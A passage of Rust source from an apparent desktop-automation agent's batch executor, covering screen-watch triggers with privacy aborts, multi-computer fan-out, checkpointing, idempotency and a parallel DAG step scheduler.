                    if st.control.state() == crate::control::RunState::Paused {
                        paused = true;
                        break;
                    }
                    if crate::interrupt::global().is_aborted() {
                        aborted = true;
                        break;
                    }
                    if steered {
                        break;
                    }
                    let mut visual_changed = false;
                    if let Some((new_seq, tiles, _bbox)) = wait_res {
                        since_seq = new_seq;
                        dirty_tiles = tiles;
                        visual_changed = true;
                    }
                    if !has_explicit_predicates {
                        if visual_changed {
                            triggered = true;
                            break;
                        }
                        continue;
                    }
                    if let Some(ref want_app) = expect_app {
                        invalidate_frontmost_app_cache();
                        let ok = current_frontmost_app_opt()
                            .map(|cur| cur.to_ascii_lowercase().contains(want_app))
                            .unwrap_or(false);
                        app_matched = Some(ok);
                    }
                    if let Some(ref want_title) = expect_window_title {
                        let ok = current_active_window_title_opt()
                            .map(|cur| cur.to_ascii_lowercase().contains(want_title))
                            .unwrap_or(false);
                        title_matched = Some(ok);
                    }
                    if let Some(ref needle) = expect_ocr {
                        let rate_ok = last_ocr_at
                            .map(|t| t.elapsed() >= Duration::from_millis(250))
                            .unwrap_or(true);
                        if rate_ok && (visual_changed || last_ocr_at.is_none()) {
                            last_ocr_at = Some(Instant::now());
                            match check_watch_trigger_ocr(needle, region) {
                                WatchOcrResult::Matched => {
                                    ocr_matched = Some(true);
                                }
                                WatchOcrResult::NotMatched => {
                                    ocr_matched = Some(false);
                                }
                                WatchOcrResult::Unavailable => {
                                    ocr_unavailable = true;
                                    ocr_matched = Some(false);
                                    if !match_mode_any {
                                        break;
                                    }
                                }
                            }
                        }
                    }
                    if evaluate_watch_predicates(
                        match_mode_any,
                        app_matched,
                        title_matched,
                        ocr_matched,
                        visual_changed,
                    ) {
                        triggered = true;
                        break;
                    }
                }

                // `[W35-03]` Visual quiescence debounce (`settle_ms`) before firing `trigger_steps`.
                if triggered && settle_ms > 0 {
                    let settle_start = Instant::now();
                    let settle_cap = Instant::now() + Duration::from_millis(settle_ms.saturating_mul(3).max(settle_ms));
                    let mut quiet_since = Instant::now();
                    while quiet_since.elapsed() < Duration::from_millis(settle_ms) {
                        if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                            return Err(format!(
                                "[PRIVACY REDACTED] watch_trigger aborted: sensitive app '{app}' became frontmost."
                            ));
                        }
                        if st.control.state() == crate::control::RunState::Paused {
                            paused = true;
                            triggered = false;
                            break;
                        }
                        if crate::interrupt::global().is_aborted() {
                            aborted = true;
                            triggered = false;
                            break;
                        }
                        if st.control.current_steer_gen() != seen_steer || st.control.pending_steer_count() > 0 {
                            steered = true;
                            triggered = false;
                            break;
                        }
                        if Instant::now() >= settle_cap {
                            break;
                        }
                        let rem = Duration::from_millis(settle_ms).saturating_sub(quiet_since.elapsed());
                        let slice = (rem.as_millis() as u64).min(100).max(1);
                        if let Some((new_seq, tiles, _)) = ring.wait_for_change(since_seq, region, min_dirty_tiles, slice).await {
                            since_seq = new_seq;
                            dirty_tiles = tiles;
                            quiet_since = Instant::now();
                        }
                    }
                    settled_ms = settle_start.elapsed().as_millis() as u64;
                }

                let waited_ms = start.elapsed().as_millis() as u64;
                if waited_ms > 0 {
                    crate::vision_ring::global_efficiency().record_zero_token_idle_ms(waited_ms);
                }
                let execution_result = if triggered && !trigger_steps.is_empty() {
                    if let Some(app) = crate::privacy::global().check_frontmost_sensitive() {
                        return Err(format!(
                            "[PRIVACY REDACTED] watch_trigger aborted: sensitive app '{app}' became frontmost."
                        ));
                    }
                    if st.control.state() == crate::control::RunState::Paused {
                        paused = true;
                        triggered = false;
                        None
                    } else {
                        let mut sub_args = a.clone();
                        if let Some(obj) = sub_args.as_object_mut() {
                            obj.remove("action");
                            obj.remove("region");
                            obj.remove("min_dirty_tiles");
                            obj.remove("expect_ocr");
                            obj.remove("expect_app");
                            obj.remove("expect_window_title");
                            obj.remove("match_mode");
                            obj.remove("settle_ms");
                            obj.remove("timeout_ms");
                            obj.insert("steps".into(), Value::Array(trigger_steps));
                        }
                        Some(Box::pin(run_batch_inner(st, &sub_args)).await?)
                    }
                } else {
                    None
                };
                return Ok(serde_json::json!({
                    "ok": true,
                    "action": "watch_trigger",
                    "triggered": triggered,
                    "paused": paused,
                    "waited_ms": waited_ms,
                    "settled_ms": settled_ms,
                    "dirty_tiles": dirty_tiles,
                    "app_matched": app_matched,
                    "title_matched": title_matched,
                    "ocr_matched": ocr_matched,
                    "ocr_unavailable": ocr_unavailable,
                    "aborted": aborted,
                    "steered": steered,
                    "execution_result": execution_result,
                })
                .to_string());
            }
            _ => {}
        }
    }
    if a.get("undo_last").and_then(|v| v.as_bool()).unwrap_or(false) || a.get("undo").is_some() {
        let count = a.get("undo").and_then(|v| v.as_u64()).unwrap_or(1) as usize;
        return crate::undo::undo_last(count);
    }
    // `[W36-01]` batch_id is scoped via `tokio::task_local!` ACTIVE_BATCH_ID in `run_batch`.

    // 0b. Multi-Computer Fleet Fan-Out (computers="all" or computers=["mini","macbook","windows"])
    if let Some(comp_val) = a.get("computers") {
        if let Some(hub) = crate::client::reach(st).cloned() {
            let t0 = Instant::now();
            let mut base_args = a.clone();
            if let Some(obj) = base_args.as_object_mut() {
                obj.remove("computers");
                obj.remove("computer");
            }
            let mut targets: Vec<(String, Option<crate::hub::Node>)> = Vec::new();
            let want_all = comp_val.as_str().map(|x| x.eq_ignore_ascii_case("all")).unwrap_or(false);
            if want_all {
                targets.push((hub.cfg.name.clone(), None));
                for n in hub.nodes() {
                    targets.push((n.name.clone(), Some(n)));
                }
            } else if let Some(arr) = comp_val.as_array() {
                for item in arr {
                    if let Some(q) = item.as_str() {
                        match hub.resolve(Some(q)) {
                            Ok(crate::hub::Target::Local) => targets.push((hub.cfg.name.clone(), None)),
                            Ok(crate::hub::Target::Remote(n)) => targets.push((n.name.clone(), Some(n))),
                            Err(e) => return Err(format!("Fleet fan-out target '{q}': {e}")),
                        }
                    }
                }
            }
            if targets.is_empty() {
                return Err("Fleet fan-out: no online target computers matched".into());
            }
            let mut set = tokio::task::JoinSet::new();
            for (idx, (cname, node_opt)) in targets.into_iter().enumerate() {
                let st_c = st.clone();
                let hub_c = hub.clone();
                let args_c = base_args.clone();
                crate::client::spawn(&mut set,async move {
                    let s0 = Instant::now();
                    let res = match node_opt {
                        None => run_batch(&st_c, &args_c).await,
                        Some(node) => {
                            let v = hub_c.forward(&node, "Batch", args_c).await;
                            let is_err = v.get("isError").and_then(|x| x.as_bool()).unwrap_or(false);
                            let txt = v["content"][0]["text"].as_str().unwrap_or("").to_string();
                            if is_err { Err(txt) } else { Ok(txt) }
                        }
                    };
                    (idx, cname, s0.elapsed().as_millis(), res)
                });
            }
            let mut rows = Vec::new();
            while let Some(j) = set.join_next().await {
                if let Ok(r) = j { rows.push(r); }
            }
            rows.sort_by_key(|r| r.0);
            let ok_n = rows.iter().filter(|r| r.3.is_ok()).count();
            let mut out = vec![format!(
                "[Fleet Fan-Out: {ok_n}/{} computers succeeded in {}ms]",
                rows.len(),
                t0.elapsed().as_millis()
            )];
            for (_, cname, ms, res) in rows {
                match res {
                    Ok(txt) => out.push(format!("=== {cname} ({ms}ms) OK ===
{txt}")),
                    Err(err) => out.push(format!("=== {cname} ({ms}ms) ERR ===
{err}")),
                }
            }
            return Ok(out.join("
"));
        }
    }
    let macro_steps: Option<Vec<Value>> = if let Some(pb) = a.get("playbook").and_then(|v| v.as_str()).filter(|s| !s.is_empty()) {
        Some(expand_playbook(pb, a)?)
    } else if let Some(mname) = a.get("macro").and_then(|v| v.as_str()).filter(|s| !s.is_empty()) {
        let macros = load_macros_arc(&st.cfg.dir);
        Some(macros.get(mname).cloned().ok_or_else(|| format!("Batch macro '{mname}' not found (hint: use SiteMemory action='macro_list')"))?)
    } else {
        None
    };
    let steps_slice: &[Value] = if let Some(ref ms) = macro_steps {
        ms.as_slice()
    } else {
        a.get("steps")
            .and_then(|v| v.as_array())
            .map(|v| v.as_slice())
            .ok_or("Batch requires 'steps' array or 'macro' name")?
    };
    let stream_queue = a.get("stream_queue").and_then(|v| v.as_bool()).unwrap_or(false);
    let mut drained_initial_steps: Vec<Value> = Vec::new();
    if steps_slice.is_empty() && stream_queue {
        while drained_initial_steps.len() < BATCH_MAX_STEPS {
            if let Some(qstep) = pop_safe_live_step(&st.control) {
                drained_initial_steps.push(qstep);
            } else {
                break;
            }
        }
    }
    let steps: &[Value] = if !drained_initial_steps.is_empty() {
        drained_initial_steps.as_slice()
    } else {
        steps_slice
    };
    if steps.is_empty() {
        return Err("Batch 'steps' array cannot be empty".into());
    }
    if steps.len() > BATCH_MAX_STEPS {
        return Err(format!("Batch supports at most {BATCH_MAX_STEPS} steps per call"));
    }
    let default_on_error = a
        .get("on_error")
        .and_then(|v| v.as_str())
        .unwrap_or("stop");
    let mode_str = a.get("mode").and_then(|v| v.as_str()).unwrap_or("");
    let goal_mode = mode_str.eq_ignore_ascii_case("goal");
    let parallel = a.get("parallel").and_then(|v| v.as_bool()).unwrap_or(false) || mode_str.eq_ignore_ascii_case("parallel");
    let chunk_act_enabled = !parallel
        && (a.get("chunk_act").and_then(|v| v.as_bool()).unwrap_or(false)
            || mode_str.eq_ignore_ascii_case("chunk_act"));
    let bound_steps = crate::pilot::from_json::plan(steps, a)?;
    let steps = bound_steps.as_deref().unwrap_or(steps);
    let coalesced_steps = if chunk_act_enabled || a.get("coalesce").and_then(|v| v.as_bool()).unwrap_or(false) {
        let (merged, saved) = crate::pilot::batch_coalesce::coalesce_batch_json_steps(steps);
        if saved > 0 { Some(merged) } else { None }
    } else {
        None
    };
    let steps = coalesced_steps.as_deref().unwrap_or(steps);
    let pre_plan_rtc_epoch = crate::pilot::zero_gap::global_metrics()
        .rtc_generation
        .load(std::sync::atomic::Ordering::Relaxed);
    if let Some(cur_tid) = a
        .get("task_id")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(0);
        if let Ok(mut lw) = crate::pilot::lookahead_warmer::global_lookahead_warmer().lock() {
            let _ = lw.consume_for_task(cur_tid, pre_plan_rtc_epoch, now_ms);
        }
    }
    let live_chunk_plan = if chunk_act_enabled {
        Some(crate::pilot::zero_gap::plan_live_batch_chunks(steps))
    } else {
        None
    };
    // Bounded Stage 6 LookaheadWarmer (max_ahead = 1, ActionClass::Free only) paired with RTC.
    if chunk_act_enabled {
        if let Some(hint) = a.get("lookahead_next").and_then(|v| v.as_object()) {
            let next_tid = hint.get("task_id").and_then(|v| v.as_str()).unwrap_or("");
            let next_kind = hint
                .get("kind")
                .or_else(|| hint.get("tool"))
                .and_then(|v| v.as_str())
                .unwrap_or("");
            let next_args = hint.get("args").cloned().unwrap_or_else(|| json!({}));
            let mem_high = hint
                .get("memory_pressure_high")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let now_ms = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_millis() as u64)
                .unwrap_or(0);
            let post_plan_rtc_epoch = crate::pilot::zero_gap::global_metrics()
                .rtc_generation
                .load(std::sync::atomic::Ordering::Relaxed);
            let verdict = crate::pilot::lookahead_warmer::global_lookahead_warmer()
                .lock()
                .ok()
                .map(|mut lw| {
                    lw.schedule_checked_action(
                        next_tid,
                        next_kind,
                        &next_args,
                        post_plan_rtc_epoch,
                        now_ms,
                        mem_high,
                    )
                });
            if let Some(crate::pilot::lookahead_warmer::LookaheadVerdict::Scheduled {
                epoch,
                task_id,
                kind,
            }) = verdict
            {
                if kind == "warm_local_model_async" {
                    #[cfg(target_os = "macos")]
                    tokio::spawn(async move {
                        let t0 = std::time::Instant::now();
                        if crate::pilot::local::start_warm_background(None).await.is_ok() {
                            if let Ok(mut lw) =
                                crate::pilot::lookahead_warmer::global_lookahead_warmer().lock()
                            {
                                let _ = lw.mark_ready(
                                    &task_id,
                                    epoch,
                                    t0.elapsed().as_millis() as u64,
                                );
                            }
                        }
                    });
                    #[cfg(not(target_os = "macos"))]
                    let _ = (epoch, task_id);
                } else if let Ok(mut lw) =
                    crate::pilot::lookahead_warmer::global_lookahead_warmer().lock()
                {
                    let _ = lw.cancel("unsupported_lookahead_kind", false);
                }
            }
        }
    }
    let preflight = crate::pilot::batch_preflight::preflight_validate_json_batch(
        st,
        steps,
        parallel,
        default_on_error,
    );
    if !preflight.ok {
        return Err(preflight.format_error());
    }
    let _spec_probes = crate::pilot::speculative_probe::fence_global_batch_readonly_prefix(steps);
    let ordered = validate_step_order(steps, &default_on_error)?;
    let auto_dag = mode_str.eq_ignore_ascii_case("auto") || (parallel && ordered);
    let task_id = a
        .get("task_id")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string);
    let resume = a.get("resume").and_then(|v| v.as_bool()).unwrap_or(false);
    let max_chars = a.get("max_chars_per_step").and_then(|v| v.as_u64()).unwrap_or(220).clamp(60, 8000) as usize;
    let compact = a.get("compact").and_then(|v| v.as_bool()).unwrap_or(false);
    let profile_name = a.get("profile").and_then(|v| v.as_str()).unwrap_or("default");
    let profile_map = if steps_need_profile(steps) {
        crate::vault::load_profile_arc(&st.cfg.dir, profile_name)
            .unwrap_or_else(crate::vault::empty_profile_arc)
    } else {
        crate::vault::empty_profile_arc()
    };
    let return_only = a.get("return_only").and_then(|v| v.as_str()).unwrap_or("all").to_ascii_lowercase();
    let mut vars: BTreeMap<String, String> = BTreeMap::new();
    if let Some(vobj) = a.get("vars").and_then(|v| v.as_object()) {
        for (k, v) in vobj {
            let s = v.as_str().map(str::to_string).unwrap_or_else(|| v.to_string());
            vars.insert(k.clone(), s);
        }
    }

    // `[W31-03]` Deterministic Dry-Run Flight-Plan Preview (zero side effects + ghost overlay trajectory).
    if a.get("dry_run_preview").and_then(|v| v.as_bool()).unwrap_or(false) {
        return run_batch_dry_run_preview(st, a, steps);
    }

    let batch_start = Instant::now();

    // `AF-11` Disk-persisted atomic config/service rollback transaction guard (`transaction_files` + `verify_cmd`).
    let tx_files: Vec<std::path::PathBuf> = a
        .get("transaction_files")
        .and_then(|v| v.as_array())
        .map(|arr| {
            arr.iter()
                .filter_map(|item| item.as_str().map(str::trim).filter(|s| !s.is_empty()))
                .map(std::path::PathBuf::from)
                .collect()
        })
        .unwrap_or_default();
    let verify_cmd: Option<String> = a
        .get("verify_cmd")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(str::to_string);
    let mut sys_tx: Option<crate::pilot::sys_tx::SysTransaction> = if !tx_files.is_empty() {
        let tx_id = format!(
            "batch_{}_{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_millis())
                .unwrap_or(0)
        );
        let refs: Vec<&std::path::Path> = tx_files.iter().map(|p| p.as_path()).collect();
        Some(crate::pilot::sys_tx::SysTransaction::begin(
            &st.cfg.dir.join("tx"),
            &tx_id,
            &refs,
        )?)
    } else {
        None
    };

    // Load or initialize durable checkpoint if task_id is provided
    let mut checkpoint: Option<TaskCheckpoint> = task_id.as_ref().map(|tid| {
        if resume {
            if let Some(mut existing) = durable::load_task(&st.cfg.dir, tid) {
                existing.total_steps = steps.len();
                existing.status = "running".into();
                existing.updated_at = durable::now_iso();
                return existing;
            }
        }
        TaskCheckpoint {
            task_id: tid.clone(),
            created_at: durable::now_iso(),
            updated_at: durable::now_iso(),
            total_steps: steps.len(),
            completed_steps: 0,
            status: "running".into(),
            steps: BTreeMap::new(),
        }
    });

    let mut cp_writer: Option<AsyncCheckpointWriter> = checkpoint
        .as_ref()
        .map(|cp| AsyncCheckpointWriter::new(&st.cfg.dir, &cp.task_id));
    if let (Some(ref cp), Some(ref w)) = (&checkpoint, &cp_writer) {
        w.enqueue(cp.clone());
    }

    let mut lines: Vec<String> = vec![String::new(); steps.len()];
    let mut step_times: Vec<u64> = Vec::with_capacity(steps.len());
    let mut completed = 0usize;
    let mut skipped_resume = 0usize;
    let mut skipped_idem = 0usize;
    let mut failed = false;
    let mut quiet_before = false;
    let batch_auto_heal = a.get("auto_heal").and_then(|v| v.as_bool()).unwrap_or(goal_mode);
    let prefetch_next_target = a
        .get("prefetch_next_target")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let mut speculative_prefetch_hits: usize = 0;
    let mut effective_total_steps: usize = steps.len();
    let mut prefetched_next: Option<(usize, String, [i32; 4], u64, u64)> = None;
    let subbatch_json = a.get("__subbatch_json").and_then(|v| v.as_bool()).unwrap_or(false);
    let mut subbatch_results: Vec<Option<SubBatchStepResult>> = if subbatch_json {
        vec![None; steps.len()]
    } else {
        Vec::new()
    };
    let mut subbatches_pushed = 0usize;
    let mut subbatch_steps_pushed = 0usize;
    let mut last_output = String::new();
    let _batch_auto_guard = crate::interrupt::global().enter_automation();

    if auto_dag {
        // Event-Driven Ready-Queue Fair DAG Scheduler: O(N+E) pre-allocated graph, 32-wide ceiling,
        // per-computer fairness + remote sub-batch pushdown for dual-Mac fan-out, and coalesced checkpointing.
        let plan = BatchDagPlan::build(steps);
        let mut dag_deps: Vec<Vec<String>> = vec![Vec::new(); steps.len()];
        for (src, children) in plan.dependents.iter().enumerate() {
            let src_id = format!("s{src}");
            for &dst in children {
                dag_deps[dst].push(src_id.clone());
            }
        }
        let mut task_machine = crate::pilot::task_state::TaskMachine::running();
        let task_steps: Vec<crate::pilot::task_state::PlanStep> = steps
            .iter()
            .enumerate()
            .map(|(i, s)| {
                let tool_name = s.get("tool").and_then(|v| v.as_str()).unwrap_or("step");
                let mutates = !matches!(
                    tool_name,
                    "Snapshot" | "Screenshot" | "Scrape" | "Wait" | "DisplayInventory" | "Process" | "Computers"
                );
                crate::pilot::task_state::PlanStep::new(format!("s{i}"), tool_name, mutates)
                    .with_deps(std::mem::take(&mut dag_deps[i]))
            })
            .collect();
        if let Err(err) = task_machine.set_plan(task_steps) {
            return Err(format!("Batch DAG validation failed: {err}"));
        }
        let mut sched = FairDagScheduler::new(plan, BATCH_MAX_CONCURRENCY);
        let mut join_set: tokio::task::JoinSet<Vec<BatchStepOutcome>> = tokio::task::JoinSet::new();
        let mut launch_wave = 0usize;
        let mut steer_interrupted = false;
        let total_steps = steps.len();

        while sched.remaining() > 0 {
            let steer_seen_gen = st.control.current_steer_gen();
            if !subbatch_json {
                let pending_steers = st.control.drain_steer();
                if !pending_steers.is_empty() {
                    let summary = drain_dag_on_steer(
                        &st.control,
                        &pending_steers,
                        &mut join_set,
                        &mut sched,
                        &mut lines,
                        &mut completed,
                        total_steps,
                        true,
                        &mut checkpoint,
                        &cp_writer,
                    )
                    .await;
                    lines.push(summary);
                    steer_interrupted = true;
                    break;
                }
            }
            if let Err(abort_msg) = crate::interrupt::check_interrupt() {
                join_set.abort_all();
                failed = true;
                lines.push(format!("[auto_dag] ABORTED: {abort_msg}"));
                break;
            }
            if st.control.state() == crate::control::RunState::Stopped {
                join_set.abort_all();
                failed = true;
                lines.push("[auto_dag] stopped by user control".into());
                break;
            }
            let mut launched_any = false;
            if !failed {
                launch_wave += 1;
                let wtag = launch_wave;

                // Remote Sub-Batch Pushdown: coalesce >= 2 independent ready steps targeting the same remote spoke
                if !subbatch_json {
                    if let Some(hub) = crate::client::reach(st) {
                        let ready_unlocked = sched.ready_unlocked_indices();
                        let mut candidates: Vec<PushdownCandidate> = Vec::new();
                        let mut node_map: HashMap<String, crate::hub::Node> = HashMap::new();
                        let mut meta_map: HashMap<usize, SubBatchStepMeta> = HashMap::new();

                        for idx in ready_unlocked {
                            let step = &steps[idx];
                            let Some(comp) = step_target_computer(step) else {
                                continue;
                            };
                            let Ok(crate::hub::Target::Remote(node)) = hub.resolve(Some(comp)) else {
                                continue;
                            };
                            let tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("").to_string();
                            let save_as = step.get("save_as").and_then(|v| v.as_str()).map(str::to_string);
                            let idem_key = step
                                .get("idempotency_key")
                                .and_then(|v| v.as_str())
                                .map(str::trim)
                                .filter(|s| !s.is_empty())
                                .map(str::to_string);

                            if resume && save_as.is_none() {
                                if let Some(ref cp) = checkpoint {
                                    if let Some(prev) = cp.steps.get(&idx) {
                                        if prev.status == "ok" {
                                            completed += 1;
                                            skipped_resume += 1;
                                            lines[idx] = format!(
                                                "[{} w{wtag}] SKIP-RESUME {tool} (already ok at {}): {}",
                                                idx + 1,
                                                prev.completed_at,
                                                prev.summary
                                            );
                                            sched.pop_for_pushdown(&[idx]);
                                            sched.mark_completed(idx);
                                            let _ = task_machine.complete_step(&format!("s{idx}"), format!("resume-skip:{tool}"));
                                            launched_any = true;
                                            continue;
                                        }
                                    }
                                }
                            }
                            if save_as.is_none() {
                                if let Some(ref ik) = idem_key {
                                    let ef = infer_step_expect_file(step, &tool, None);
                                    match durable::evaluate_and_reconcile_idempotency(
                                        &st.cfg.dir,
                                        ik,
                                        ef.as_deref(),
                                    ) {
                                        IdempotencyDecision::Proceed => {}
                                        IdempotencyDecision::SkipCompleted(prev)
                                        | IdempotencyDecision::SkipReconciled(prev)
                                        | IdempotencyDecision::SkipInFlightUnreconciled(prev) => {
                                            completed += 1;
                                            skipped_idem += 1;
                                            lines[idx] = format!(
                                                "[{} w{wtag}] SKIP-IDEMPOTENT {tool} (key={ik}, done {}): {}",
                                                idx + 1,
                                                prev.completed_at,
                                                prev.summary
                                            );
                                            sched.pop_for_pushdown(&[idx]);
                                            sched.mark_completed(idx);
                                            launched_any = true;
                                            continue;
                                        }
                                    }
                                }
                            }

                            let raw_args = step.get("args").cloned().unwrap_or_else(|| json!({}));
                            let step_args = prepare_step_args(raw_args, &profile_map, &vars);
                            if !is_step_pushdown_eligible(step, &tool, &step_args, batch_auto_heal) {
                                continue;
                            }
                            let substep = build_remote_substep(step, &tool, step_args.clone());
                            let node_name = node.name.clone();
                            node_map.entry(node_name.clone()).or_insert(node);
                            meta_map.insert(
                                idx,
                                SubBatchStepMeta {
                                    orig_idx: idx,
                                    tool,
                                    save_as,
                                    idem_key,
                                    step_args,
                                    step_raw: step.clone(),
                                },
                            );
                            candidates.push(PushdownCandidate {
                                orig_idx: idx,
                                node_name,
                                substep,
                            });
                        }

                        let (groups, _singles) = coalesce_remote_candidates(candidates, |name| {
                            node_map
                                .get(name)
                                .map(|n| crate::hub::subbatch_max_steps(&n.version))
                                .unwrap_or(BATCH_MAX_STEPS)
                        });
                        for group in groups {
                            let Some(node) = node_map.get(&group.node_name).cloned() else {
                                continue;
                            };
                            sched.pop_for_pushdown(&group.orig_indices);
                            let mut metas = Vec::with_capacity(group.orig_indices.len());
                            for &oi in &group.orig_indices {
                                if let Some(m) = meta_map.remove(&oi) {
                                    metas.push(m);
                                }
                            }
                            if metas.len() != group.substeps.len() {
                                continue;
                            }
                            subbatches_pushed += 1;
                            subbatch_steps_pushed += metas.len();
                            launched_any = true;
                            let st_c = st.clone();
                            let hub_c = hub.clone();
                            let tid_c = task_id.clone();
                            let substeps = group.substeps;
                            crate::client::spawn(&mut join_set,async move {
                                execute_remote_subbatch_group(
                                    st_c,
                                    hub_c,
                                    node,
                                    metas,
                                    substeps,
                                    wtag,
                                    max_chars,
                                    batch_auto_heal,
                                    tid_c,
                                )
                                .await
                            });
                        }
                    }
                }

                while let Some(idx) = sched.pop_next_runnable() {
                    let step = &steps[idx];
                    let tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("").to_string();
                    if tool.is_empty() || tool == "Batch" {
                        sched.mark_completed(idx);
                        failed = true;
                        lines[idx] = format!("[{} w{wtag}] FAIL {tool}: nested or empty tool not allowed", idx + 1);
                        continue;
                    }
                    let save_as = step.get("save_as").and_then(|v| v.as_str()).map(str::to_string);
                    let idem_key = step
                        .get("idempotency_key")
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .map(str::to_string);

                    if resume && save_as.is_none() {
                        if let Some(ref cp) = checkpoint {
                            if let Some(prev) = cp.steps.get(&idx) {
                                if prev.status == "ok" {
                                    completed += 1;
                                    skipped_resume += 1;
                                    lines[idx] = format!(
                                        "[{} w{wtag}] SKIP-RESUME {tool} (already ok at {}): {}",
                                        idx + 1,
                                        prev.completed_at,
                                        prev.summary
                                    );
                                    sched.mark_completed(idx);
                                    launched_any = true;
                                    continue;
                                }
                            }
                        }
                    }
                    let step_ef = infer_step_expect_file(step, &tool, None);
                    if save_as.is_none() {
                        if let Some(ref ik) = idem_key {
                            match durable::evaluate_and_reconcile_idempotency(
                                &st.cfg.dir,
                                ik,
                                step_ef.as_deref(),
                            ) {
                                IdempotencyDecision::Proceed => {}
                                IdempotencyDecision::SkipCompleted(prev)
                                | IdempotencyDecision::SkipReconciled(prev)
                                | IdempotencyDecision::SkipInFlightUnreconciled(prev) => {
                                    completed += 1;
                                    skipped_idem += 1;
                                    lines[idx] = format!(
                                        "[{} w{wtag}] SKIP-IDEMPOTENT {tool} (key={ik}, done {}): {}",
                                        idx + 1,
                                        prev.completed_at,
                                        prev.summary
                                    );
                                    sched.mark_completed(idx);
                                    launched_any = true;
                                    continue;
                                }
                            }
                        }
                    }

                    launched_any = true;
                    let raw_args = step.get("args").cloned().unwrap_or_else(|| json!({}));
                    let mut step_args = prepare_step_args(raw_args, &profile_map, &vars);
                    crate::pilot::from_json::resolve(steps, step, &mut step_args, &vars)
                        .map_err(|e| format!("Step {} not run. {e}. Check earlier effects before retrying", idx+1))?;
                    let step_ef_resolved =
                        infer_step_expect_file(step, &tool, Some(&step_args)).or(step_ef);
                    let step_c = step.clone();
                    let st_c = st.clone();
                    let tid_c = task_id.clone();
                    let step_max_chars = if idx + 1 == total_steps && matches!(tool.as_str(), "Snapshot" | "Screenshot") {
                        65_536
                    } else {
                        max_chars
                    };
                    crate::client::spawn(&mut join_set,async move {
                        if let Some(ref ik) = idem_key {
                            let _ = durable::begin_idempotency_intent_async(
                                st_c.cfg.dir.clone(),
                                ik.clone(),
                                tid_c.clone(),
                                tool.clone(),
                                step_ef_resolved.clone(),
                            )
                            .await;
                        }
                        let (dt, attempts, step_err, mut preview, raw_text) = execute_step_with_retries(&st_c, &tool, step_args, &step_c, step_max_chars, batch_auto_heal).await;
                        if attempts > 1 && step_err.is_none() {
                            preview = format!("{preview} [recovered after {} retries]", attempts - 1);
                        }
                        if step_err.is_none() {
                            if let Some(ref ik) = idem_key {
                                let _ = durable::record_idempotency_async(
                                    st_c.cfg.dir.clone(),
                                    ik.clone(),
                                    tid_c,
                                    tool.clone(),
                                    preview.clone(),
                                )
                                .await;
                            }
                        } else if let Some(ref ik) = idem_key {
                            let _ = durable::clear_idempotency_if_inflight_async(
                                st_c.cfg.dir.clone(),
                                ik.clone(),
                                step_ef_resolved,
                            )
                            .await;
                        }
                        vec![BatchStepOutcome {
                            idx,
                            wtag,
                            tool,
                            save_as,
                            idem_key,
                            ms: dt,
                            attempts,
                            step_err,
                            preview,
                            raw_text,
                        }]
                    });
                }
            }
            if join_set.is_empty() {
                if !launched_any {
                    break;
                }
                continue;
            }
            let joined_opt = tokio::select! {
                biased;
                abort_msg = crate::interrupt::global().cancelled() => {
                    join_set.abort_all();
                    failed = true;
                    lines.push(format!("[auto_dag] ABORTED: {abort_msg}"));
                    break;
                }
                _ = st.control.wait_for_steer_since(steer_seen_gen), if !subbatch_json => {
                    let pending_steers = st.control.drain_steer();
                    if !pending_steers.is_empty() {
                        let summary = drain_dag_on_steer(
                            &st.control,
                            &pending_steers,
                            &mut join_set,
                            &mut sched,
                            &mut lines,
                            &mut completed,
                            total_steps,
                            true,
                            &mut checkpoint,
                            &cp_writer,
                        )
                        .await;
                        lines.push(summary);
                        steer_interrupted = true;
                        break;
                    }
                    continue;
                }
                res = join_set.join_next() => res,
            };
            if let Some(joined) = joined_opt {
                if let Ok(outcomes) = joined {
                    for out in outcomes {
                        let BatchStepOutcome {
                            idx,
                            wtag,
                            tool,
                            save_as,
                            idem_key,
                            ms,
                            attempts: _,
                            step_err,
                            preview,
                            raw_text,
                        } = out;
                        sched.mark_completed(idx);
                        step_times.push(ms);
                        if step_err.is_none() {
                            completed += 1;
                            let _ = task_machine.complete_step(&format!("s{idx}"), format!("{tool}:ok:{ms}ms"));
                            if let Some(k) = save_as {
                                vars.insert(k, clean_var_value(&raw_text));
                            }
                            lines[idx] = format!("[{} w{wtag}] OK   {tool} ({ms}ms): {preview}", idx + 1);
                            if let Some(ref mut cp) = checkpoint {
                                cp.steps.insert(
                                    idx,
                                    StepCheckpoint {
                                        index: idx,
                                        tool,
                                        idempotency_key: idem_key,
                                        status: "ok".into(),
                                        duration_ms: ms,
                                        completed_at: durable::now_iso(),
                                        summary: preview,
                                    },
                                );
                                cp.completed_steps = completed;
                                cp.updated_at = durable::now_iso();
                                if let Some(ref w) = cp_writer {
                                    w.enqueue(cp.clone());
                                }
                            }
                        } else {
                            let err_msg = step_err.unwrap_or(preview);
                            lines[idx] = format!("[{} w{wtag}] FAIL {tool} ({ms}ms): {err_msg}", idx + 1);
                            if let Some(ref mut cp) = checkpoint {
                                cp.steps.insert(
                                    idx,
                                    StepCheckpoint {
                                        index: idx,
                                        tool,
                                        idempotency_key: idem_key,
                                        status: "fail".into(),
                                        duration_ms: ms,
                                        completed_at: durable::now_iso(),
                                        summary: crate::util::truncate_chars(&err_msg, 180),
                                    },
                                );
                                cp.completed_steps = completed;
                                cp.updated_at = durable::now_iso();
                                if let Some(ref w) = cp_writer {
                                    w.enqueue(cp.clone());
                                }
                            }
                            if default_on_error != "continue" {
                                failed = true;
                            }
                        }
                    }
                }
            }
        }
        if steer_interrupted {
            let _ = task_machine.transition(crate::pilot::task_state::TaskStatus::Interrupted);
        } else if st.control.state() == crate::control::RunState::Stopped {
